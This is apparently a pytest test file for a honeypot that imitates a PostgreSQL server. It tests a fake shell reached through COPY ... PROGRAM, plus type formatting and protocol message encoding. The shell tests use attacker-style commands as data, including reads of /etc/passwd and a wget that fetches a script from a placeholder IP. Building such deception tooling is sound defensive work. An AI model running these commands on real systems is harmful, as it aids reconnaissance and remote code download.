import struct
import time

import pytest

from honeypot.deception.database.common import Quota
from honeypot.deception.database.postgresql.dialect import (
    PostgreSQLDialect,
    Role,
    ServerState,
    SourceState,
    format_type,
    md5_hash,
    type_modifier,
)
from honeypot.deception.database.postgresql.messages import (
    OID_BOOL,
    OID_BYTEA,
    OID_INT4,
    OID_INT8,
    OID_NUMERIC,
    OID_TEXT,
    OID_VARCHAR,
    copy_text,
    data_row,
    decode_parameter,
    parse_parameters,
    text_value,
    type_oid,
)
from honeypot.deception.database.postgresql.settings import PostgreSQLSettings
from honeypot.deception.database.postgresql.statements import run_program
from honeypot.deception.database.sql.engine import ResultColumn
from honeypot.deception.database.sql.seed import load_catalog


@pytest.fixture
def dialect() -> PostgreSQLDialect:
    settings = PostgreSQLSettings()
    server = ServerState(settings=settings, started=time.time(), tls=False, postgres_hash="md5")
    catalog = load_catalog(settings.databases, mysql=False).clone(Quota(1_000_000))
    source = SourceState(catalog=catalog, roles={"postgres": Role("postgres", superuser=True)})
    return PostgreSQLDialect(server, source)


# The shell behind COPY ... PROGRAM


@pytest.mark.parametrize(
    ("command", "status", "output"),
    [
        ("id", 0, "uid=999(postgres) gid=999(postgres) groups=999(postgres),101(ssl-cert)\n"),
        ("whoami", 0, "postgres\n"),
        ("hostname", 0, "db01\n"),
        ("pwd", 0, "/var/lib/postgresql/data\n"),
        ("echo hi", 0, "hi\n"),
        ("head -n 1 /etc/passwd", 0, "root:x:0:0:root:/root:/bin/bash\n"),
        ("tail -1 /etc/passwd", 0, "postgres:x:999:999::/var/lib/postgresql:/bin/bash\n"),
        ("grep postgres /etc/passwd", 0, "postgres:x:999:999::/var/lib/postgresql:/bin/bash\n"),
        ("grep nothing /etc/passwd", 1, ""),
        ("cat /etc/hostname | base64", 0, "ZGIwMQo=\n"),
        ("echo ZGIwMQo= | base64 -d", 0, "db01\n"),
        ("wc -l /etc/hostname", 0, "1 /etc/hostname\n"),
        ("cat /etc/hostname | wc -c", 0, "5\n"),
        ("cat /missing", 1, ""),
        ("ls /missing", 2, ""),
        ("wget http://198.51.100.9/x.sh", 127, ""),
        ("nosuchcommand", 127, ""),
        ("whoami && hostname", 0, "postgres\ndb01\n"),
        ("nosuchcommand || whoami", 0, "postgres\n"),
        ("nosuchcommand && whoami", 127, ""),
        ("echo secret > /tmp/out", 0, ""),
        ("sh -c 'id | head -c 3'", 0, "uid"),
        ("echo 'a;b' | tail -c 2", 0, "b\n"),
        ("echo 'a && b' && echo \"c || d\"", 0, "a && b\nc || d\n"),
    ],
)
def test_run_program(dialect: PostgreSQLDialect, command: str, status: int, output: str) -> None:
    assert run_program(command, dialect) == (status, output)


def test_run_program_pipes_output_between_stages(dialect: PostgreSQLDialect) -> None:
    status, output = run_program("cat /etc/passwd | grep -v nologin | head -2", dialect)
    assert status == 0
    assert output.splitlines() == [
        "root:x:0:0:root:/root:/bin/bash",
        "sync:x:4:65534:sync:/bin:/bin/sync",
    ]


def test_ls_lists_the_imitated_file_system(dialect: PostgreSQLDialect) -> None:
    status, root = run_program("ls /", dialect)
    assert status == 0
    assert {"bin", "etc", "var", "tmp"} <= set(root.split())
    _, data = run_program("ls", dialect)
    entries = data.split()
    assert {"PG_VERSION", "postgresql.conf", "pg_hba.conf"} <= set(entries)
    assert entries.index("pg_tblspc") < entries.index("PG_VERSION") < entries.index("pg_wal")
    assert run_program("ls /etc", dialect) == (0, "hostname\nos-release\npasswd\n")
    assert dialect.list_directory("/var/lib/postgresql/data/.") == dialect.list_directory(".")


# Types


@pytest.mark.parametrize(
    ("oid", "modifier", "expected"),
    [
        (OID_INT4, -1, "integer"),
        (OID_VARCHAR, 68, "character varying(64)"),
        (OID_NUMERIC, (10 << 16) + 2 + 4, "numeric(10,2)"),
        (9999, -1, "???"),
    ],
)
def test_format_type(oid: int, modifier: int, expected: str) -> None:
    assert format_type(oid, modifier) == expected


def test_type_modifier_matches_format_type() -> None:
    assert type_modifier("character varying(64)") == 68
    assert format_type(OID_NUMERIC, type_modifier("numeric(10,2)")) == "numeric(10,2)"
    assert type_modifier("integer") == -1


def test_type_oid_uses_the_declared_type_then_the_kind() -> None:
    assert type_oid(ResultColumn("a", "text", type_name="character varying(10)")) == OID_VARCHAR
    assert type_oid(ResultColumn("a", "text", type_name="integer[]")) == OID_TEXT
    assert type_oid(ResultColumn("count", "int")) == OID_INT8
    assert type_oid(ResultColumn("x", "int")) == OID_INT4
    assert type_oid(ResultColumn("x", "bool")) == OID_BOOL


def test_md5_hash() -> None:
    assert md5_hash("secret", "postgres") == "md553f48b7c4b76a86ce72276c5755f217d"


# Messages


def test_parse_parameters_stops_at_the_terminator() -> None:
    data = b"user\x00postgres\x00database\x00shop\x00\x00ignored\x00x\x00"
    assert parse_parameters(data) == {"user": "postgres", "database": "shop"}


def test_values_in_text_form() -> None:
    assert text_value(True, ResultColumn("a", "bool")) == b"t"
    assert text_value(12, ResultColumn("a", "float", type_name="numeric(10,2)")) == b"12.00"
    assert text_value("é", ResultColumn("a", "text")) == "é".encode()


def test_data_row_encodes_nulls_and_binary_values() -> None:
    columns = [ResultColumn("a", "int"), ResultColumn("b", "text")]
    row = data_row([7, None], columns, [1])
    assert (
        row == b"D" + struct.pack("!Ih", 4 + 2 + 8 + 4, 2) + struct.pack("!ii", 4, 7) + b"\xff" * 4
    )


def test_copy_text_escapes_special_characters() -> None:
    columns = [ResultColumn("a", "text"), ResultColumn("b", "text")]
    body = b"a\\tb\\\\c\\n\t\\N\n"
    assert copy_text(["a\tb\\c\n", None], columns) == b"d" + struct.pack("!I", 4 + len(body)) + body


@pytest.mark.parametrize(
    ("data", "oid", "binary", "expected"),
    [
        (b"42", OID_INT4, False, 42),
        (b"x", OID_INT4, False, "x"),
        (b"t", OID_BOOL, False, True),
        (struct.pack("!q", -5), OID_INT8, True, -5),
        (b"\x01\x02", OID_BYTEA, True, "\\x0102"),
        (b"plain", OID_TEXT, False, "plain"),
    ],
)
def test_decode_parameter(data: bytes, oid: int, binary: bool, expected: object) -> None:
    assert decode_parameter(data, oid, binary) == expected
